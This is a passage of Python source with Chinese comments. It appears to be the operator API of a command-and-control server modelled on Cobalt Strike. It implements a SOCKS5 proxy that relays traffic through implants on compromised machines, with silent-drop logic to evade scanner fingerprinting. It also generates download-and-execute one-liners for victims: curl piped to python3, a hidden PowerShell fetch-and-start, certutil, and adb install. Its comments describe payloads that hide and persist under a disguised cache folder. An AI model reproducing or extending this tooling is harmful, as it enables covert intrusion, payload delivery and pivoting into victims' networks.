"""操作员 API：REST + WebSocket + SOCKS5 隧道。

对标 Cobalt Strike 的 teamserver/client 分离与 Mythic 的 REST 语义，
但默认只监听 127.0.0.1 且强制 Bearer Token，避免 Mythic 早期版本
「暴露在公网的 teamserver」那一类事故。

认证
    POST /api/login  {"password": "..."}  ->  {"token": "..."}
    其余接口  Authorization: Bearer <token>
    Token 由服务端启动时随机生成，写入配置；支持 API_TOKEN 环境变量覆盖。
"""

import base64
import hashlib
import hmac
import ipaddress
import json
import os
import re
import select
import socket
import struct
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from ..common import codec
from ..common.protocol import MSG_STREAM, envelope, now_ms

_WS_GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"


def _ct_eq(a, b):
    """常量时间字符串比较。

    token / 口令比较用 == 会在第一个不同字节处提前返回，攻击者能靠
    响应耗时差异逐字节猜出正确值（公网 5000 端口上的 token 是唯一
    防线，实测这种时间侧信道在局域网内可分辨到毫秒级差异）。
    compare_digest 需要两侧同类型，统一转 UTF-8 bytes。
    """
    if not isinstance(a, str) or not isinstance(b, str):
        return False
    try:
        return hmac.compare_digest(a.encode("utf-8"), b.encode("utf-8"))
    except Exception:
        return False


class BodyError(Exception):
    """请求体层面的协议错误（长度非法 / 超限 / 截断 / JSON 坏）。

    单独一类而不是复用 KeyError / ValueError，是为了让 dispatch 能把它
    翻译成对应的 4xx 状态码，而不是一律 500 或一律「缺少参数」。
    """

    def __init__(self, code, msg):
        Exception.__init__(self, msg)
        self.code = code
        self.msg = msg


# ---------------------------------------------------------------- WebSocket --
def ws_accept_key(key: str) -> str:
    return base64.b64encode(
        hashlib.sha1((key + _WS_GUID).encode()).digest()).decode()


def ws_encode(payload: bytes, opcode: int = 1) -> bytes:
    head = bytearray([0x80 | opcode])
    n = len(payload)
    if n < 126:
        head.append(n)
    elif n < 65536:
        head.append(126)
        head += struct.pack(">H", n)
    else:
        head.append(127)
        head += struct.pack(">Q", n)
    return bytes(head) + payload


class WsReader:
    """WebSocket 帧读取器（带自持缓冲）。

    为什么不用 `rfile.read(n)` 直接拼帧：`read(n)` 在缓冲区里剩的字节不足
    n 时只会返回已有的那部分（BufferedReader 对 socket 的语义是
    「最多读 n 字节」，不是「读满 n 字节」）。按原写法逐个字段读，
    一旦某个字段跨了 TCP 分段，后续字段就会错位，控制台收到一堆乱码帧
    然后断连。这里统一走 _take(n)：凑不满就一直读，凑满才切走。

    自持缓冲还有个附带好处：调用方即使在中途异常退出，已收字节仍留在
    _buf 里，不会污染下一条连接的状态。
    """

    def __init__(self, rfile):
        self.rfile = rfile
        self._buf = b""

    def _need(self, n):
        while len(self._buf) < n:
            chunk = self.rfile.read(n - len(self._buf))
            if not chunk:
                raise ConnectionError("ws 关闭")
            self._buf += chunk

    def _take(self, n):
        self._need(n)
        out, self._buf = self._buf[:n], self._buf[n:]
        return out

    def recv(self):
        b1, b2 = self._take(2)
        opcode = b1 & 0x0F
        masked = b2 & 0x80
        n = b2 & 0x7F
        if n == 126:
            n = struct.unpack(">H", self._take(2))[0]
        elif n == 127:
            n = struct.unpack(">Q", self._take(8))[0]
        mask = self._take(4) if masked else b"\x00" * 4
        data = bytearray(self._take(n)) if n else bytearray()
        if masked:
            for i in range(len(data)):
                data[i] ^= mask[i % 4]
        return opcode, bytes(data)


# --------------------------------------------------------------- SOCKS5 隧道 --
class SocksStream:
    """一条 SOCKS5 客户端连接对应的植入体流。"""

    def __init__(self, server, sess, client_sock, stream_id):
        self.server = server
        self.sess = sess
        self.client = client_sock
        self.stream_id = stream_id
        self.closed = False
        # 植入体的 connect 结果。SOCKS5 协议要求先回 REP 再传数据，
        # 而 REP 必须反映「目标端口到底通不通」，所以这里必须等植入体
        # 明确回报 ok/fail 才能给客户端答复。早期实现直接回 REP=0，
        # 结果是连一个根本没监听的端口也报「成功」，浏览器拿到空流。
        self.opened = threading.Event()
        self.ok = False

    def on_status(self, ok: bool):
        self.ok = bool(ok)
        self.opened.set()

    def __call__(self, data: bytes, close: bool):
        # 注册进 sess.streams 的是本对象，core 用 cb(data, close) 调用，
        # 这样既保留了旧的调用约定，又能在同一个对象上挂 on_status。
        self.from_implant(data, close)

    def from_implant(self, data: bytes, close: bool):
        try:
            if data:
                self.client.sendall(data)
        except Exception:
            self.closed = True
        if close:
            self.close()

    def close(self):
        if self.closed:
            return
        self.closed = True
        try:
            self.client.close()
        except Exception:
            pass
        self.sess.streams.pop(self.stream_id, None)


class SocksServer:
    """SOCKS5（CONNECT only），流量经植入体转发。

    支持 RFC 1929 用户名密码认证：配了 user/password 就只接受「带认证」
    的客户端，未认证的连接在方法协商阶段直接拒掉。这样可以直接绑
    0.0.0.0 暴露到公网，操作员在浏览器/curl 里填 IP + 账号密码即可，
    不需要再折腾 SSH 隧道。

    为什么必须带认证才能开公网：无认证的 SOCKS5 是开放代理，任何人扫到
    端口就能借肉鸡网络上网，流量全算在你服务器头上，还会把你的出口 IP
    拉进各种黑名单。
    """

    def __init__(self, server, host="127.0.0.1", port=1080,
                 user="", password=""):
        self.server = server
        self.host = host
        self.port = port
        self.user = user or ""
        self.password = password or ""
        self._sock = None
        # 认证失败计数与临时封禁。暴力破解 SOCKS 密码的成本必须被抬高，
        # 否则 20 位随机密码也架不住分布式慢速爆破。
        self._lock = threading.Lock()
        self._fails = {}      # ip -> 连续失败次数
        self._bans = {}       # ip -> 解封时间戳

    @property
    def auth_required(self):
        return bool(self.user and self.password)

    def _banned(self, ip):
        with self._lock:
            until = self._bans.get(ip)
            if until is None:
                return False
            if time.time() >= until:
                self._bans.pop(ip, None)
                self._fails.pop(ip, None)
                return False
            return True

    def _note_fail(self, ip, max_fail=6, ban_secs=900):
        with self._lock:
            n = self._fails.get(ip, 0) + 1
            self._fails[ip] = n
            if n >= max_fail:
                self._bans[ip] = time.time() + ban_secs
                self._fails[ip] = 0
                self._gc_locked()
                return True
            # 没到阈值也要顺手清理：_fails 的键是「每个不同的源 IP」，
            # 公网上一轮全网扫描就能塞进几十万条，字典只增不减
            # 长期跑下去是稳定的内存泄漏。惰性清理放在这里而不是起
            # 定时线程，是为了不在 accept 路径之外再引入一个线程。
            if len(self._fails) > 4096:
                self._gc_locked()
        return False

    def _gc_locked(self):
        """清掉过期的封禁与不再增长的失败计数。调用方必须已持锁。"""
        now = time.time()
        for ip in [k for k, exp in self._bans.items() if exp <= now]:
            self._bans.pop(ip, None)
            # 封禁到期后失败计数一起归零，否则解禁后一次手滑就又被封
            self._fails.pop(ip, None)
        # 失败计数没有时间戳，用「超过一半容量就砍掉计数为 1 的」兜底：
        # 那些是只失败过一次就再没来过的探测源，留着没有封禁价值。
        if len(self._fails) > 4096:
            for ip in [k for k, v in self._fails.items() if v <= 1]:
                self._fails.pop(ip, None)

    def _note_ok(self, ip):
        with self._lock:
            self._fails.pop(ip, None)

    @staticmethod
    def _drop(c, delay=0.0):
        """静默丢弃：不发任何字节，等一会儿再关。

        这是本类最重要的一段「反指纹」逻辑。原先未认证的探测包会收到
        `05 FF`，那一问一答就是明文自证「我是 SOCKS5 代理」，任何扫描器
        不需要做流量分析，一次握手就能确认。改成不回任何字节、随机延迟
        后关闭，对方看到的现象与「端口上跑着某个未知服务 / 被防火墙
        静默丢弃」完全一致，无法归类。
        """
        try:
            if delay:
                time.sleep(delay)
            c.close()
        except Exception:
            pass

    def start(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # 独占绑定：SO_REUSEADDR 在 Windows 上允许两个进程同绑一端口，
        # 会把客户端连接随机分给其中一个，导致 SOCKS 会话错乱。
        if hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
            s.setsockopt(socket.SOL_SOCKET, socket.SO_EXCLUSIVEADDRUSE, 1)
        else:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((self.host, self.port))
        s.listen(64)
        self._sock = s
        threading.Thread(target=self._accept_loop, daemon=True).start()
        return s

    def stop(self):
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

    def _accept_loop(self):
        while True:
            try:
                c, addr = self._sock.accept()
            except OSError:
                return
            threading.Thread(target=self._handle, args=(c, addr), daemon=True).start()

    def _recv_exact(self, sock, n):
        buf = b""
        while len(buf) < n:
            chunk = sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("socks 断开")
            buf += chunk
        return buf

    @staticmethod
    def _rep(code):
        """构造 SOCKS5 应答帧。

        BND.ADDR 用 0.0.0.0:0 是合法的（RFC 1928 允许「不关心」），
        但实测 Chrome / curl 拿到 0.0.0.0 会判为异常应答直接断开，
        而 Firefox 又必须拿到确定的地址。折中：回 127.0.0.1:0，
        所有客户端都接受，且不泄露服务器真实内网地址。
        """
        return b"\x05" + bytes([code]) + b"\x00\x01" + socket.inet_aton("127.0.0.1") + b"\x00\x00"

    def _handle(self, c, addr):
        ip = addr[0] if addr else ""
        try:
            # ---- 爆破封禁：命中就静默丢弃，不暴露任何协议痕迹 ----
            if self._banned(ip):
                self._drop(c, delay=0.3)
                return

            ver, nm = self._recv_exact(c, 2)
            if ver != 5:
                # 不是 SOCKS5（可能是 SSH / HTTP / 任意扫描探针）。
                # 静默关闭，绝不回 SOCKS 错误码，否则等于告诉对方
                # 「这个端口上跑着 SOCKS5，只是版本不对」。
                self._drop(c)
                return
            methods = self._recv_exact(c, nm)

            # ---- 方法协商 ----
            if self.auth_required:
                # 只接受 0x02（用户名密码）。
                if 0x02 not in methods:
                    # 原实现回 05 FF。但只有「知道这是 SOCKS5」的人才会
                    # 特意发一个不含 0x02 的方法列表来探测；正常扫描器
                    # 发的是垃圾字节。这里静默丢弃，不给指纹。
                    self._drop(c)
                    return
                c.sendall(b"\x05\x02")
                # ---- RFC 1929 子协商 ----
                try:
                    av, ulen = self._recv_exact(c, 2)
                    if av != 1:
                        self._drop(c)
                        return
                    uname = self._recv_exact(c, ulen).decode("utf-8", "replace")
                    plen = self._recv_exact(c, 1)[0]
                    pword = self._recv_exact(c, plen).decode("utf-8", "replace")
                except Exception:
                    c.close()
                    return
                # 定长比较，避免因长度差异泄露时间信息
                ok_u = hmac.compare_digest(uname, self.user)
                ok_p = hmac.compare_digest(pword, self.password)
                if not (ok_u and ok_p):
                    # 连续失败到阈值就临时封禁该 IP，抬高爆破成本。
                    banned = self._note_fail(ip)
                    c.sendall(b"\x01\x01")   # 1 = 认证失败
                    c.close()
                    if banned:
                        try:
                            print("[!] SOCKS 认证连续失败，已临时封禁 %s" % ip)
                        except Exception:
                            pass
                    return
                self._note_ok(ip)
                c.sendall(b"\x01\x00")       # 0 = 成功
            else:
                # 无认证模式：只接受 0x00
                if 0x00 not in methods:
                    self._drop(c)
                    return
                c.sendall(b"\x05\x00")

            ver, cmd, rsv, atyp = self._recv_exact(c, 4)
            if cmd != 1:
                c.sendall(self._rep(7))          # 7 = 不支持的命令
                c.close()
                return
            if atyp == 1:
                host = socket.inet_ntoa(self._recv_exact(c, 4))
            elif atyp == 3:
                ln = self._recv_exact(c, 1)[0]
                host = self._recv_exact(c, ln).decode("latin-1")
            elif atyp == 4:
                host = socket.inet_ntop(socket.AF_INET6, self._recv_exact(c, 16))
            else:
                c.sendall(self._rep(8))          # 8 = 不支持的地址类型
                c.close()
                return
            port = struct.unpack(">H", self._recv_exact(c, 2))[0]

            sess = self.server.registry.get(self.server.cfg.get("_socks_target") or "")
            if sess is None:
                live = [s for s in self.server.registry.all()
                        if s.alive and s.transport == "tcp"]
                if not live:
                    c.sendall(self._rep(4))      # 4 = 主机不可达（没有可用会话）
                    c.close()
                    return
                sess = live[0]

            sid = "s" + os.urandom(4).hex()
            st = SocksStream(self.server, sess, c, sid)
            sess.streams[sid] = st
            # 通知植入体开流
            self.server.send(sess, envelope(MSG_STREAM, {
                "stream": sid, "action": "open", "kind": "socks",
                "host": host, "port": port}))
            # 等植入体回报 connect 结果再答复客户端。SOCKS5 的 REP 语义是
            # 「目标端口连没连上」，不是「请求收到了」，不等就回 0。
            # 客户端会对着一个死流发数据，表现为「页面一直转圈」。
            if not st.opened.wait(20.0):
                c.sendall(self._rep(4))          # 4 = 主机不可达
                st.close()
                return
            if not st.ok:
                c.sendall(self._rep(5))          # 5 = 连接被拒绝
                st.close()
                return
            c.sendall(self._rep(0))              # 0 = 成功

            # 转发循环必须能感知「植入体那侧已经关了」。
            #
            # 原实现是裸 `while not st.closed: data = c.recv(16384)`。
            # 客户端半开（合盖、拔网线、断电）时内核不送 FIN 也不送 RST，
            # recv 永久阻塞，st.closed 也永不置位，于是线程、客户端 fd、
            # 植入体侧 socket 全部泄漏。浏览器反复开关页面几次，
            # 服务端线程数只增不减，最终 accept 排不上队。
            #
            # 改成 select 轮询（0.5s）而不是给 socket 设超时：设超时会让
            # 长时间静默的合法隧道（SSH、数据库连接池）每 N 秒被误杀。
            # 轮询只探可读性，不产生误判，且能及时看到 st.closed。
            idle = 0.0
            IDLE_LIMIT = 1800.0       # 单条隧道静默 30 分钟即回收
            while not st.closed:
                try:
                    r, _, _ = select.select([c], [], [], 0.5)
                except (OSError, ValueError):
                    break
                if not r:
                    idle += 0.5
                    if idle >= IDLE_LIMIT:
                        # 静默过久：主动关掉，避免无限期占着线程与 fd。
                        break
                    continue
                data = c.recv(16384)
                if not data:
                    break
                idle = 0.0
                self.server.send(sess, envelope(MSG_STREAM, {
                    "stream": sid, "data": data}))
            self.server.send(sess, envelope(MSG_STREAM, {
                "stream": sid, "close": True}))
            st.close()
        except Exception:
            try:
                c.close()
            except Exception:
                pass


# ------------------------------------------------------------------ API 服务 --
class _ExclusiveHTTPServer(ThreadingHTTPServer):
    """HTTP 服务的端口复用策略。

    两个平台语义完全不同，必须分开处理：

    * Windows：SO_REUSEADDR 会让两个进程同时绑上同一端口，连接被
      随机分给其中一个，控制台就会随机登到另一个实例上。所以必须关掉。
    * Linux：SO_REUSEADDR 只允许绑到 TIME_WAIT 状态的端口，不允许
      两个进程同时 listen（那要 SO_REUSEPORT，这里没开）。关掉它的唯一
      后果是：服务被 kill / systemd 重启 / 改完代码重启时，只要旧连接
      还在 TIME_WAIT（60 秒），bind 就报 EADDRINUSE 起不来，部署到
      服务器后会表现成「重启就挂，等一分钟又能起来」，非常难查。

    所以：Windows 关，其它平台开。
    """

    allow_reuse_address = (os.name != "nt")
    daemon_threads = True
    # 每连接一线程的模型必须有上限：慢连接 / 连接洪水不该把线程数打到无限。
    # 超限时直接关掉新连接（不排队、不起线程），控制台正常请求远低于这个数。
    request_cap = 256

    def __init__(self, *args, **kwargs):
        self._req_slots = threading.BoundedSemaphore(self.request_cap)
        ThreadingHTTPServer.__init__(self, *args, **kwargs)

    def process_request(self, request, client_address):
        if not self._req_slots.acquire(blocking=False):
            try:
                self.shutdown_request(request)
            except Exception:
                pass
            return
        try:
            ThreadingHTTPServer.process_request(self, request, client_address)
        except Exception:
            self._req_slots.release()
            raise

    def process_request_thread(self, request, client_address):
        try:
            ThreadingHTTPServer.process_request_thread(self, request, client_address)
        finally:
            self._req_slots.release()


class OperatorAPI:
    def __init__(self, server):
        self.server = server
        self.cfg = server.cfg
        self.token = os.environ.get("YITIAN_API_TOKEN") or self.cfg.api_token
        self._httpd = None
        self._ws_clients = []
        self._ws_lock = threading.Lock()
        # 登录失败计数：{ip: [失败时间戳...]}。窗口 15 分钟、阈值 10 次。
        self._login_fails = {}
        self._login_lock = threading.Lock()
        # 待删除产物：{绝对路径: threading.Timer}
        # 不能写完 socket 就 os.remove：装了迅雷/IDM 时页面里的 <a download>
        # 只是把 URL 交给下载器，下载器会自己再发一次（甚至分段多次）。
        # 首次响应写完就删盘，那一轮撞 404，而服务器上文件已经没了。
        # 所以延迟删除：默认 120 秒宽限期，期间任意次请求都能拿到字节，
        # 每取一次重置倒计时，宽限期过后才真正 unlink。
        self._pending_del = {}
        self._pending_lock = threading.Lock()
        # 一次性公开下载票据：{token: {"fp","exp","left","name"}}
        #
        # 一行命令 `curl -fsSL .../x.py?token=...` 必须把 API token 明文塞进
        # 命令行，它会出现在目标机的 ps、命令历史、代理日志里。
        # 所以另开一条窄口：短随机 token、只映射单个文件、默认 10 分钟过期、
        # 取满次数即失效。被截获也只能再取一次那份载荷。
        self._share = {}
        self._share_lock = threading.Lock()
        server.registry.subscribe(self._broadcast)

    # ----------------------------------------------------- 一次性下载票据 --
    def make_share(self, fp, ttl=600, uses=3):
        """为 fp 生成一次性下载票据，返回 (token, 过期秒数)。

        关键：票据指向的是 `shares/` 目录下的独立副本，不是 payloads
        里的原件。原因是两条产品行为会直接撞车：

          * 控制台「生成后自动下载并删除服务器副本」默认勾选，下载成功后
            会调 `?delete=1&grace=0` 立刻 unlink 原件；
          * 一行命令链接（`/dl/<token>`）指向的正是这个原件。

        结果是：操作员看到界面上的「一行命令」，复制去目标机执行时
        文件已经被删了，返回 404，而且这个 404 看起来像「链接过期」。
        极难联想到是「自动删副本」把它删掉了。实测复现。

        副本放在 payloads 同级的 shares/ 下，与原件生命周期解耦：
        原件随时可删，票据仍然有效到 TTL 用尽。过期后由 _purge_shares
        统一清理，不在 payloads 列表里出现（那个目录只列 payloads/）。
        """
        import secrets
        import shutil
        tok = secrets.token_urlsafe(18)
        name = os.path.basename(fp)
        dst = fp
        try:
            sdir = os.path.join(os.path.dirname(self.cfg.path), "shares")
            os.makedirs(sdir, exist_ok=True)
            # 副本名带票据前缀，不能直接用 name。
            #
            # 用 name 会让同名产物互相覆盖：第一张票据还没过期，它指向的
            # 文件已被第二张票据的副本换成别的内容，目标机拉到与票据不对应
            # 的载荷，sha256 与体积全对不上。
            # 加 tok[:10] 前缀后每张票据各一份，孤儿副本由 _purge_share_files
            # 按「不再被引用」回收。
            cand = os.path.join(sdir, "%s_%s" % (tok[:10], name))
            # 用 copyfile 而不是 copy2：copy2 会带上原件 mtime，原件可能是一
            # 小时前构建的，副本一落地就看起来很老，_purge_share_files 的
            # 300 秒宽限期形同虚设，合法的一次下载会变 404。
            # 副本的 mtime 必须是签发票据的这一刻。
            shutil.copyfile(fp, cand)
            os.utime(cand, None)
            dst = cand
        except Exception:
            # 复制失败（磁盘满 / 权限）时退回原件，功能降级但不能报错。
            # 否则整个构建接口都会因为签名失败而 500。
            dst = fp
        with self._share_lock:
            # 顺手清掉已过期的，避免长期运行后字典无限膨胀
            now = time.time()
            for k in [k for k, v in self._share.items() if v["exp"] <= now]:
                self._share.pop(k, None)
            self._share[tok] = {"fp": dst, "exp": now + ttl,
                                "left": uses, "name": name}
        # 在锁外调用：_purge_share_files 自己要拿同一把锁，
        # threading.Lock 不可重入，放在 with 里会直接死锁。
        self._purge_share_files()
        return tok, ttl

    def _purge_share_files(self):
        """清掉 shares/ 里不再被任何票据引用的副本。

        票据用尽/过期后，字典里的条目没了，但磁盘副本还在，长期运行
        会在 shares/ 堆一堆孤儿文件。这里按「当前有效票据引用的路径集合」
        做差集清理，只在 make_share 时顺手跑一次。

        注意 take_share 里不要调用本函数：它被调用时 dispatch 还没
        开始读文件，任何在此刻发生的删除都会把一次合法下载变成 404。
        """
        try:
            sdir = os.path.join(os.path.dirname(self.cfg.path), "shares")
            if not os.path.isdir(sdir):
                return
            with self._share_lock:
                live = {os.path.abspath(v["fp"]) for v in self._share.values()}
            now = time.time()
            for n in os.listdir(sdir):
                p = os.path.abspath(os.path.join(sdir, n))
                if p in live:
                    continue
                try:
                    # 再给 5 分钟宽限：可能有请求正读到一半
                    if now - os.path.getmtime(p) > 300:
                        os.remove(p)
                except OSError:
                    pass
        except Exception:
            pass

    def take_share(self, tok, consume=True):
        """核销一次票据，返回 (磁盘路径, 原始文件名)；无效/过期/用尽返回 (None, "")。

        consume=False 用于 HEAD 探测：只验证不扣次数。否则 `curl -I`
        或者某些下载器/杀软的「先探一下」会把一次机会白吃掉，目标机上
        真正去拉时就是 404。
        """
        with self._share_lock:
            it = self._share.get(tok)
            if not it:
                return None, ""
            if it["exp"] <= time.time() or it["left"] <= 0:
                return None, ""
            # 先确认文件还在，再扣次数。
            # 反过来的话（先扣再查），文件已被回收时会白白烧掉一次机会，
            # 3 次用尽的票据可能连一次都没真正下载成功。
            if not os.path.isfile(it["fp"]):
                return None, ""
            if consume:
                it["left"] -= 1
            # 用尽后不立刻摘条目，只靠 left<=0 挡住后续请求。
            #
            # 本函数返回路径后 dispatch 才去 open(fp) 读字节。若这里把条目
            # 从字典删掉，另一个线程在 make_share 里算出的有效票据引用集合
            # 里就没有这个文件，一次合法下载会被判成孤儿删掉。
            # 条目保留到 exp 到期，过期清理统一在 make_share 里做。
            return it["fp"], it.get("name") or os.path.basename(it["fp"])

    # --------------------------------------------------- 一行命令生成 ----
    def _public_base(self):
        """推断目标机视角下可访问的基地址。

        优先用配置里的 public_host（有 CDN / 反代时必须显式配），
        否则取本机首个非回环 IPv4。不能用 127.0.0.1，一行命令是在
        目标机上执行的，127.0.0.1 指的是目标机自己。
        """
        host = (self.cfg.get("public_host") or "").strip()
        if not host:
            for ip in _local_ips():
                if not ip.startswith("127.") and not ip.startswith("169.254."):
                    host = ip
                    break
        if not host:
            host = "127.0.0.1"
        return "http://%s:%d" % (host, _int(self.cfg.get("api_port"), 5000, 1, 65535))

    def _attach_oneliner(self, h, result, kind, ttl=600, uses=3):
        """给构建结果补上「一行下载即运行」的命令与链接。

        kind: "windows" | "linux" | "android"
        返回本次写入的字段字典（同时就地写进 result）。
        """
        fp = result.get("path") or ""
        if not fp or not os.path.isfile(fp):
            return {}
        name = os.path.basename(fp)
        # 按真实后缀校正 kind。调用方传的 kind 按构建语言定，但一行命令
        # 必须匹配后缀才能跑起来：Linux 轨的 .py 要 curl|python3，
        # Windows 的 .exe 要 powershell，.apk 要 adb install。
        low = name.lower()
        if low.endswith(".apk"):
            kind = "android"
        elif low.endswith(".exe") or low.endswith(".dll"):
            kind = "windows"
        tok, ttl = self.make_share(fp, ttl=ttl, uses=uses)
        url = "%s/dl/%s" % (self._public_base(), tok)
        result["download_url"] = url
        result["download_name"] = name
        result["share_ttl"] = ttl
        result["share_uses"] = uses

        if kind == "linux":
            # 三种形态都给，按目标机情况挑：
            #   1) 管道直跑：不留文件，stub 内部会自己落盘到 ~/.cache
            #   2) 落盘再跑：便于人工核对
            #   3) 无 python 时先装（debian/ubuntu）
            py = "python3"
            result["oneliner"] = "curl -fsSL %s | %s -" % (url, py)
            result["oneliner_save"] = (
                "curl -fsSL %s -o /tmp/.fcc.py && %s /tmp/.fcc.py" % (url, py))
            result["oneliner_install"] = (
                "curl -fsSL %s | %s -" % (url, py))
            result["note"] = ("管道形态下 stub 会自动把 zipapp 落到 "
                              "~/.cache/fontconfig/ 并用 execv 接管，"
                              "因此 autohide / autopersist 依然生效。")
        elif kind == "android":
            # Android 没有一行命令下载即运行：APK 必须经系统安装器落地。
            # 套 Windows 的 powershell 模板只会产出安卓上不存在的命令。
            # 这里给两条真实路径：已 root 走 adb / 终端 pm，
            # 未 root 走浏览器下载再点击安装。
            result["oneliner"] = "adb install -r %s" % url
            result["oneliner_save"] = (
                "curl -fsSL %s -o /tmp/.sys.apk && adb install -r /tmp/.sys.apk"
                % url)
            result["note"] = ("Android 无法管道执行，必须安装。已 root 或有 "
                              "adb 的机器用 adb install；否则把链接发到目标机"
                              "浏览器打开并允许「安装未知来源应用」。")
        else:
            # Windows：powershell -w hidden 不弹窗；IWR 走系统代理与 TLS 栈，
            # 比 certutil 更不容易被出口设备按 UA 拦。下载到 %TEMP% 后
            # Start-Process 拉起，父进程立刻退出，不留 cmd 窗口。
            ps = ("powershell -nop -w hidden -c \""
                  "$u='%s';$p=Join-Path $env:TEMP '%s';"
                  "iwr -UseBasicParsing $u -OutFile $p;"
                  "Start-Process -FilePath $p\"" % (url, name))
            result["oneliner"] = ps
            # 备用：certutil 在部分受限 PowerShell 环境更稳（不走 IWR 的
            # 进度条与 TLS 版本协商），但会留一条 certutil 进程记录。
            result["oneliner_certutil"] = (
                "certutil -urlcache -split -f %s \"%%TEMP%%\\%s\" "
                "&& start \"\" \"%%TEMP%%\\%s\"" % (url, name, name))
            result["note"] = ("PowerShell 形态在 Win10/11 默认可用；"
                              "若目标禁用了 PowerShell，改用 certutil 备用行。")
        _keys = ("download_url", "download_name", "share_ttl", "share_uses",
                 "oneliner", "oneliner_save", "oneliner_install",
                 "oneliner_certutil", "oneliner_win", "note")
        return {k: result[k] for k in _keys if k in result}

    # ------------------------------------------------------- 产物延迟删除 --
    def _purge_file(self, fp):
        """宽限期到点后真正删盘。"""
        with self._pending_lock:
            self._pending_del.pop(fp, None)
        try:
            if os.path.isfile(fp):
                os.remove(fp)
        except OSError:
            pass

    def schedule_delete(self, fp, delay=120):
        """安排 fp 在 delay 秒后删除；重复调用会重置倒计时。

        delay<=0 表示立即删。
        """
        with self._pending_lock:
            old = self._pending_del.pop(fp, None)
            if old is not None:
                old.cancel()
            if delay <= 0:
                timer = None
            else:
                timer = threading.Timer(delay, self._purge_file, args=(fp,))
                # daemon：服务重启时不该被这些定时器挂住
                timer.daemon = True
                self._pending_del[fp] = timer
        if timer is not None:
            timer.start()
        else:
            self._purge_file(fp)

    def cancel_delete(self, fp):
        """取消待删（操作员改主意 / 又勾掉了自动删除）。"""
        with self._pending_lock:
            t = self._pending_del.pop(fp, None)
        if t is not None:
            t.cancel()

    def cancel_pending_for(self, name):
        """撤销某个载荷名下的全部待删任务（同名重建时用）。

        场景：先建 yj_a 勾了自动下载（排了 120 秒后删），紧接着又用同一个
        名字建一次，新产物覆盖了同一路径。旧定时器到点按路径 unlink。
        删掉的是新文件：操作员刚生成的载荷在服务器上凭空消失，
        而此时他可能还没下载完。定时器只认路径不认文件身份，
        所以只能在新构建落地时主动撤销。

        按扩展名逐个撤：同一个 name 在不同语言轨下产物扩展名不同
        （.exe / .py / .apk），而删除队列里的键是绝对路径。
        """
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        for ext in (".exe", ".py", ".apk", ".dll", ".bin", ""):
            self.cancel_delete(os.path.join(pdir, name + ext))

    def _broadcast(self, kind, data):
        """向所有 WS 客户端推一条事件。

        锁只用来取快照，绝不在持锁期间写 socket。原实现在 `with` 里
        逐个 `wfile.write`，而 write 是会阻塞的：某个浏览器标签被挂起、
        或走弱网，它的 TCP 接收窗口填满后 write 直接卡住，锁一直被
        这个死客户端拿着，其余所有客户端一条事件都收不到，控制台表现为
        「整片界面停止刷新」，但 HTTP 接口一切正常，极难定位。
        这类问题叫队头阻塞（head-of-line blocking）。

        半开连接（对端断电/拔网线）不会让 write 立刻报错，会一直往内核
        缓冲区塞。所以这里先用 select 探一次可写性：不可写就直接踢掉，
        而不是让 write 阻塞。不用 settimeout，Python 的 socket
        超时对读和写是同一个设置，给写设了超时，空闲连接的 recv 也会
        每 10 秒抛一次超时，反而把正常的控制台踢下线（实测踩到）。
        """
        msg = json.dumps({"kind": kind, "data": _jsonable(data)},
                         ensure_ascii=False)
        payload = ws_encode(msg.encode("utf-8"), 1)
        with self._ws_lock:
            targets = list(self._ws_clients)
        dead = []
        for conn, wfile in targets:
            try:
                # 写缓冲区已满 / 连接已断 → select 会在 0 秒内返回不可写。
                # 这不是「忙」，是「对面已经不收了」，只能踢掉。
                _, writable, _ = select.select([], [conn], [], 0)
                if not writable:
                    dead.append((conn, wfile))
                    continue
                wfile.write(payload)
                wfile.flush()
            except Exception:
                dead.append((conn, wfile))
        if dead:
            with self._ws_lock:
                for item in dead:
                    if item in self._ws_clients:
                        self._ws_clients.remove(item)
            for conn, _wf in dead:
                try:
                    conn.close()
                except Exception:
                    pass

    def start(self):
        api = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"
            server_version = "yitian"

            # 单文件控制台只用内联脚本/样式、data:/blob: 图片和同源 WS；
            # 不允许外链脚本、外链样式、iframe 嵌套。
            _CSP = ("default-src 'self'; script-src 'self' 'unsafe-inline'; "
                    "style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; "
                    "connect-src 'self' ws: wss:; frame-ancestors 'none'; base-uri 'none'")

            # 请求体上限。上传接口按 base64 收 96 MB 原文件，线上体积约
            # 128 MB，这里留到 140 MB 的余量；再大的一律 413。
            _MAX_BODY = 140 * 1024 * 1024

            # 单条连接的空闲超时。
            #
            # 不设的话，一个建连后不发任何字节的客户端会把这个线程永久挂住
            # （rfile.readline 阻塞在 recv 上）。ThreadingHTTPServer 每个连接
            # 一个线程，几十条慢连接就能把线程池吃干净，表现为控制台打不开。
            #
            # 取值要够大：/api/loot 上传 128 MB 走的是慢速公网，中间还要过
            # Cloudflare 与 Caddy 两层。Caddy 侧 read_timeout 是 180s，
            # 这里给 300s 保证「Caddy 先超时、Python 后超时」，报错落在
            # 反代层而不是让请求在本进程里被砍成半截。
            timeout = 300

            def log_message(self, *a):
                pass

            def end_headers(self):
                # 所有响应（_send/_stream/_console/OPTIONS/101/416）统一挂
                # 安全头。Caddy 在域名入口也设了同名头；源站直连时同样生效。
                self.send_header("X-Content-Type-Options", "nosniff")
                self.send_header("X-Frame-Options", "SAMEORIGIN")
                self.send_header("Referrer-Policy", "no-referrer")
                BaseHTTPRequestHandler.end_headers(self)

            # ---------------------------------------------------- 工具 --
            def _cors_headers(self):
                """给所有响应挂上跨域头，让浏览器里的图形界面能直接连。

                为什么放开到 *：这个 API 的唯一凭据是 Bearer token，而
                token 走的是 Authorization 头，不是 Cookie。带 Cookie 的
                跨站请求才会被浏览器自动附带凭据，这里没有 Cookie，
                所以 `*` 不会让任何人「借」到别人的身份——没有 token
                就是 401，跟从哪个页面发出来的无关。

                反过来，如果卡一个 Origin 白名单，图形界面换个端口、
                用 Electron 的 file:// 或者从内网另一台机器打开，
                都会静默失败，而报错信息只有浏览器控制台里一句
